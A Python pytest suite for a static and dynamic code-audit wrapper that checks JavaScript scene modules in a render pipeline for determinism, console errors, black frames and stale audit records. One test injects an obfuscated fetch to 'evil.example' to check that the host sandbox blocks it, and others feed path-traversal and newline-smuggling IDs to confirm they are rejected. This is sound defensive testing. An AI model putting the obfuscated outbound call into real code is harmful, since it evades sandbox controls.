"""Statik/dinamik denetim sarmalayicisi (_kod_denetim): kapali kapi, iki surec karsilastirmasi, bayat rapor."""
import hashlib
import json
import subprocess
import sys
from pathlib import Path

import numpy as np
import pytest

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import _kod_denetim  # noqa: E402

SAHTE_KOK = Path(__file__).resolve().parent / "fixtures" / "kod_runtime_kok"


def _png(yol: Path, deger: int, gurultu: int = 0):
    import cv2
    rng = np.random.default_rng(gurultu)
    img = np.full((36, 64, 3), 0, np.uint8)
    img[:, :32] = deger
    img[:, 32:] = 255 - deger
    if gurultu:
        img = np.clip(img.astype(int) + rng.integers(-40, 40, img.shape), 0, 255).astype(np.uint8)
    yol.parent.mkdir(parents=True, exist_ok=True)
    cv2.imwrite(str(yol), img)


class SahteCapture:
    """capture.mjs yerine: --out klasorune PNG yazar, --verify'a deterministic cevabi verir."""

    def __init__(self, farkli=False, siyah=False, stderr="", verify_ok=True):
        self.farkli, self.siyah, self.stderr, self.verify_ok = farkli, siyah, stderr, verify_ok
        self.cagrilar = []

    def __call__(self, komut, **kw):
        self.cagrilar.append(list(komut))
        if "--verify" in komut:
            out = "deterministic: yes" if self.verify_ok else "deterministic: NO"
            return subprocess.CompletedProcess(komut, 0 if self.verify_ok else 1, out, self.stderr)
        out = Path(komut[komut.index("--out") + 1])
        kareler = [int(x) for x in komut[komut.index("--frames") + 1].split(",")]
        surec = sum(1 for c in self.cagrilar if "--out" in c)
        for k in kareler:
            deger = 0 if self.siyah else 60 + k + (surec if self.farkli else 0)
            if self.siyah:
                import cv2
                out.mkdir(parents=True, exist_ok=True)
                cv2.imwrite(str(out / f"{k:06d}.png"), np.zeros((36, 64, 3), np.uint8))
            else:
                _png(out / f"{k:06d}.png", deger)
        return subprocess.CompletedProcess(komut, 0, "[capture] ok", self.stderr)


@pytest.fixture
def araclar(monkeypatch, tmp_path):
    monkeypatch.setenv("FF_KOD_RUNTIME_KOK", str(SAHTE_KOK))
    cap = tmp_path / "capture.mjs"
    cap.write_text("// sahte", encoding="utf-8")
    monkeypatch.setattr(_kod_denetim, "_capture_yolu", lambda: cap)
    monkeypatch.setattr(_kod_denetim, "_node_yolu", lambda: "/usr/bin/node")
    return cap


def test_statik_node_yoksa_kapali_kapi(monkeypatch):
    monkeypatch.setattr(_kod_denetim, "_node_yolu", lambda: None)
    cagrildi = []
    r = _kod_denetim.statik_denetle("export const duration = 1;", calistir=lambda *a, **k: cagrildi.append(a))
    assert r["ok"] is False
    assert r["ihlaller"][0]["kural"] == "denetleyici_yok"
    assert cagrildi == []


def test_statik_betik_yoksa_kapali_kapi(monkeypatch, tmp_path):
    monkeypatch.setenv("FF_KOD_RUNTIME_KOK", str(tmp_path))
    monkeypatch.setattr(_kod_denetim, "_node_yolu", lambda: "/usr/bin/node")
    r = _kod_denetim.statik_denetle("x", calistir=lambda *a, **k: pytest.fail("cagrilmamali"))
    assert r["ok"] is False and r["ihlaller"][0]["kural"] == "denetleyici_yok"


def _statik_kok(tmp_path, monkeypatch):
    (tmp_path / "denetim").mkdir()
    (tmp_path / "denetim" / "statik.mjs").write_text("//", encoding="utf-8")
    monkeypatch.setenv("FF_KOD_RUNTIME_KOK", str(tmp_path))
    monkeypatch.setattr(_kod_denetim, "_node_yolu", lambda: "/usr/bin/node")


def test_statik_ihlal_json_ayristirilir(monkeypatch, tmp_path):
    _statik_kok(tmp_path, monkeypatch)
    cikti = {"ok": False, "ihlaller": [{"kural": "math_random", "satir": 3, "sutun": 5, "mesaj": "Math.random yasak"}]}
    alinan = {}

    def sahte(komut, **kw):
        alinan.update(komut=komut, girdi=kw.get("input"))
        return subprocess.CompletedProcess(komut, 1, json.dumps(cikti), "")

    r = _kod_denetim.statik_denetle("Math.random()", mod="set", calistir=sahte)
    assert r["ok"] is False
    assert r["ihlaller"][0]["kural"] == "math_random"
    assert alinan["girdi"] == "Math.random()"
    assert alinan["komut"][-2:] == ["--mod", "set"]


def test_statik_temiz(monkeypatch, tmp_path):
    _statik_kok(tmp_path, monkeypatch)
    r = _kod_denetim.statik_denetle(
        "x", calistir=lambda k, **kw: subprocess.CompletedProcess(k, 0, '{"ok":true,"ihlaller":[]}', ""))
    assert r == {"ok": True, "ihlaller": []}


def test_statik_cikis_kodu_ve_json_celisirse_kapali(monkeypatch, tmp_path):
    _statik_kok(tmp_path, monkeypatch)
    r = _kod_denetim.statik_denetle(
        "x", calistir=lambda k, **kw: subprocess.CompletedProcess(k, 1, '{"ok":true,"ihlaller":[]}', ""))
    assert r["ok"] is False
    r2 = _kod_denetim.statik_denetle("x", calistir=lambda k, **kw: subprocess.CompletedProcess(k, 0, "bozuk", ""))
    assert r2["ok"] is False and r2["ihlaller"][0]["kural"] == "denetleyici_hata"


def test_statik_boyut_python_tarafinda(monkeypatch, tmp_path):
    _statik_kok(tmp_path, monkeypatch)
    r = _kod_denetim.statik_denetle("x" * 65537, calistir=lambda *a, **k: pytest.fail("cagrilmamali"))
    assert r["ok"] is False and r["ihlaller"][0]["kural"] == "boyut"


def test_dinamik_gecer_ve_uc_kare(araclar, tmp_path):
    html = tmp_path / "p.html"
    html.write_text("<html></html>", encoding="utf-8")
    sahte = SahteCapture()
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 48, calistir=sahte)
    assert r["ok"] is True, r
    assert len(r["kareler"]) == 3
    out_cagrilari = [c for c in sahte.cagrilar if "--out" in c]
    assert len(out_cagrilari) == 2
    assert all(c[c.index("--frames") + 1] == "0,24,47" for c in out_cagrilari)
    assert any("--verify" in c for c in sahte.cagrilar)
    assert all("--flags" not in c for c in sahte.cagrilar)


def test_dinamik_iki_surec_farkli_bayt_belirlenimci_degil(araclar, tmp_path):
    html = tmp_path / "p.html"
    html.write_text("x", encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 48, calistir=SahteCapture(farkli=True))
    assert r["ok"] is False
    assert {i["kural"] for i in r["ihlaller"]} == {"belirlenimci_degil"}


def test_dinamik_verify_basarisiz_belirlenimci_degil(araclar, tmp_path):
    html = tmp_path / "p.html"
    html.write_text("x", encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 48, calistir=SahteCapture(verify_ok=False))
    assert r["ok"] is False
    assert "belirlenimci_degil" in {i["kural"] for i in r["ihlaller"]}


def test_dinamik_konsol_hatasi_ihlal(araclar, tmp_path):
    html = tmp_path / "p.html"
    html.write_text("x", encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 48,
                                     calistir=SahteCapture(stderr="Error: FF konsol hatasi: dokunma"))
    assert r["ok"] is False
    assert "konsol" in {i["kural"] for i in r["ihlaller"]}


def test_dinamik_siyah_kare(araclar, tmp_path):
    html = tmp_path / "p.html"
    html.write_text("x", encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 48, calistir=SahteCapture(siyah=True))
    assert r["ok"] is False
    assert "siyah_kare" in {i["kural"] for i in r["ihlaller"]}


def test_dinamik_capture_yoksa_kapali(monkeypatch, tmp_path):
    monkeypatch.setattr(_kod_denetim, "_capture_yolu", lambda: None)
    r = _kod_denetim.dinamik_denetle(tmp_path / "p.html", tmp_path / "t", 24,
                                     calistir=lambda *a, **k: pytest.fail("cagrilmamali"))
    assert r["ok"] is False and r["ihlaller"][0]["kural"] == "capture_hata"


def test_dinamik_chrome_bayragi_doluysa_flags(araclar, tmp_path, monkeypatch):
    monkeypatch.setattr(_kod_denetim._kod_runtime, "CHROME_EK_BAYRAK", "--enable-unsafe-webgpu")
    html = tmp_path / "p.html"
    html.write_text("x", encoding="utf-8")
    sahte = SahteCapture()
    _kod_denetim.dinamik_denetle(html, tmp_path / "tmp", 10, calistir=sahte)
    assert all(c[c.index("--flags") + 1] == "--enable-unsafe-webgpu" for c in sahte.cagrilar)


def test_look0_dinamik_uyari(tmp_path):
    temiz = [tmp_path / f"t{i}.png" for i in range(3)]
    for p in temiz:
        _png(p, 80)
    assert _kod_denetim.look0_dinamik_uyari(temiz) == []
    gren = [tmp_path / f"g{i}.png" for i in range(3)]
    for i, p in enumerate(gren):
        _png(p, 80, gurultu=i + 1)
    uyarilar = _kod_denetim.look0_dinamik_uyari(gren)
    assert len(uyarilar) == 1


MODUL = b"export const duration=1;"


def _serbest_kok(film: Path, plan: str, html: str, durum="gecti", **ek):
    kod = film / "03_previz" / "kod"
    (kod / "serbest").mkdir(parents=True, exist_ok=True)
    (kod / f"{plan}.html").write_text(html, encoding="utf-8")
    (kod / "serbest" / f"{plan}.mjs").write_bytes(MODUL)
    denetim = {"durum": durum, "modul_sha256": hashlib.sha256(MODUL).hexdigest(),
               "runtime_surum": _kod_denetim._kod_runtime.runtime_surumu(), "zaman": "x", **ek}
    (kod / "serbest" / f"{plan}.json").write_text(json.dumps({"surum": 1, "denetim": denetim}), encoding="utf-8")
    return kod / f"{plan}.html"


def test_denetim_gecerli_mi_html_degisse_de_gecerli(tmp_path):
    """I4: gecerlilik HTML'e degil modul + runtime surumune bagli; HTML her render'da yeniden kurulur."""
    film = tmp_path / "film"
    html = _serbest_kok(film, "p1", "<html>1</html>")
    assert _kod_denetim.denetim_gecerli_mi(film, "p1", html) == (True, "")
    html.write_text("<html>3840x2160 overlay</html>", encoding="utf-8")
    assert _kod_denetim.denetim_gecerli_mi(film, "p1", html) == (True, "")
    html.unlink()
    assert _kod_denetim.denetim_gecerli_mi(film, "p1") == (True, "")


def test_denetim_gecerli_mi_modul_bir_bayt_degisince_bayat(tmp_path):
    film = tmp_path / "film"
    html = _serbest_kok(film, "p1", "<html>1</html>")
    (film / "03_previz" / "kod" / "serbest" / "p1.mjs").write_bytes(MODUL + b" ")
    ok, neden = _kod_denetim.denetim_gecerli_mi(film, "p1", html)
    assert ok is False and "modül" in neden


def test_denetim_gecerli_mi_runtime_surumu_degisince_bayat(tmp_path):
    film = tmp_path / "film"
    _serbest_kok(film, "p1", "x", runtime_surum="eski-runtime")
    ok, neden = _kod_denetim.denetim_gecerli_mi(film, "p1")
    assert ok is False and "runtime" in neden.lower()


def test_denetim_gecerli_mi_modul_ozeti_zorunlu(tmp_path):
    """M1: gecti kaydinda modul_sha256 bos ise bayat sayilir."""
    film = tmp_path / "film"
    _serbest_kok(film, "p1", "x", modul_sha256=None)
    assert _kod_denetim.denetim_gecerli_mi(film, "p1")[0] is False


def test_denetim_gecerli_mi_kaldi_ya_da_yok(tmp_path):
    film = tmp_path / "film"
    html = _serbest_kok(film, "p1", "x", durum="kaldi")
    assert _kod_denetim.denetim_gecerli_mi(film, "p1", html)[0] is False
    assert _kod_denetim.denetim_gecerli_mi(film, "p2", html)[0] is False


def test_runtime_surumu_kok_dosyasi_degisince_degisir(tmp_path, monkeypatch):
    import shutil as sh
    kok = tmp_path / "kok"
    sh.copytree(SAHTE_KOK, kok)
    monkeypatch.setenv("FF_KOD_RUNTIME_KOK", str(kok))
    a = _kod_denetim._kod_runtime.runtime_surumu()
    assert a == _kod_denetim._kod_runtime.runtime_surumu()
    (kok / "test").mkdir(exist_ok=True)
    (kok / "test" / "x.mjs").write_text("// testler sayilmaz", encoding="utf-8")
    assert _kod_denetim._kod_runtime.runtime_surumu() == a
    hedef = kok / "host" / "sahne.html"
    hedef.write_text(hedef.read_text(encoding="utf-8") + "\n", encoding="utf-8")
    assert _kod_denetim._kod_runtime.runtime_surumu() != a


def test_denetim_muhru_alanlari(tmp_path):
    film = tmp_path / "film"
    (film / "03_previz" / "kod" / "serbest").mkdir(parents=True)
    m = _kod_denetim.denetim_muhru(film, "p1", "abc", "z")
    assert m == {"durum": "gecti", "modul_sha256": "abc", "runtime_surum": _kod_denetim._kod_runtime.runtime_surumu(),
                 "bake_sha256": None, "zaman": "z"}


def test_denetim_yaz(tmp_path):
    film = tmp_path / "film"
    yol = _kod_denetim.denetim_yaz(film, "p1", {"ok": True})
    assert yol == film / "03_previz" / "kod" / "denetim" / "p1.json"
    assert json.loads(yol.read_text())["ok"] is True
    with pytest.raises(ValueError):
        _kod_denetim.denetim_yaz(film, "../x", {})


@pytest.mark.kod_render
def test_dinamik_gercek_basit_sahne_gecer(tmp_path):
    import _kod_runtime
    kup = _kod_runtime.runtime_kok() / "ornekler" / "kup.mjs"
    if not kup.is_file() or not (_kod_runtime.runtime_kok() / "host" / "ff-host.js").is_file():
        pytest.skip("kod_runtime (1B) henuz yok: ornekler/kup.mjs ve host/ff-host.js gerekir")
    film = tmp_path / "film"
    (film / "03_previz").mkdir(parents=True)
    shot = {"id": "p1", "duration_s": 1.0}
    html = tmp_path / "p1.html"
    html.write_text(_kod_runtime.serbest_html(shot, film, kup, 320, 180, 24), encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "d", 24)
    assert r["ok"] is True, r



@pytest.mark.kod_render
def test_dinamik_gercek_izinsiz_fetch_konsol_ihlali(tmp_path):
    """I2: host fetch korumasi; statik denetimden kacan izinsiz istek dinamik denetimde konsol ihlalidir."""
    import _kod_runtime
    kup = (_kod_runtime.runtime_kok() / "ornekler" / "kup.mjs").read_text(encoding="utf-8")
    sizinti = kup.replace("export async function init(ctx) {",
                          "export async function init(ctx) {\n  try { await globalThis['fe' + 'tch']"
                          "('https://evil.example/x'); } catch (e) { /* yutulsa da host bildirir */ }", 1)
    assert sizinti != kup, "kup.mjs init imzasi degisti"
    modul = tmp_path / "sizinti.mjs"
    modul.write_text(sizinti, encoding="utf-8")
    film = tmp_path / "film"
    (film / "03_previz").mkdir(parents=True)
    html = tmp_path / "p1.html"
    html.write_text(_kod_runtime.serbest_html({"id": "p1", "duration_s": 1.0}, film, modul, 320, 180, 24),
                    encoding="utf-8")
    r = _kod_denetim.dinamik_denetle(html, tmp_path / "d", 24)
    assert r["ok"] is False
    assert any(i["kural"] == "konsol" and "izinsiz kaynak" in i["mesaj"] for i in r["ihlaller"]), r


@pytest.mark.parametrize("kimlik", ["p1\n", "abc\n"])
def test_plan_ve_set_kimligi_satir_sonu_kabul_etmez(tmp_path, kimlik):
    """M5: kimlik denetimi `$` sonundaki satir sonunu kabul etmesin (fullmatch)."""
    import _kod_tarif
    with pytest.raises(ValueError):
        _kod_denetim.koken_yolu(tmp_path, kimlik)
    katalog = _kod_tarif.katalog_yukle(Path(__file__).resolve().parent.parent / "kod_runtime")
    assert _kod_tarif.tarif_dogrula({"set_id": kimlik}, katalog)[1], "set_id hata vermeli"
    with pytest.raises(ValueError):
        _kod_tarif.set_oku(tmp_path, kimlik)
